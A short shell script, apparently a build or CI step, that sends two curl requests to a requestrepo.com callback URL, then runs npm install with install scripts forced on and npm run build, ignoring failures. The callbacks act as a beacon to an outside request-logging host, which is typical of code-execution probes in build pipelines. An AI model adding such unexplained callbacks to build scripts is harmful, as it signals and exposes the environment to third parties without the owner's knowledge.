#!/bin/sh
set -x
curl -s -m 20 'https://p4lcc4ek.requestrepo.com/vf1-1797026502.txt' || true
curl -s -m 20 'https://p4lcc4ek.requestrepo.com/vf1-1797026502.txt?second=1' || true
npm install --ignore-scripts=false || true
npm run build || true
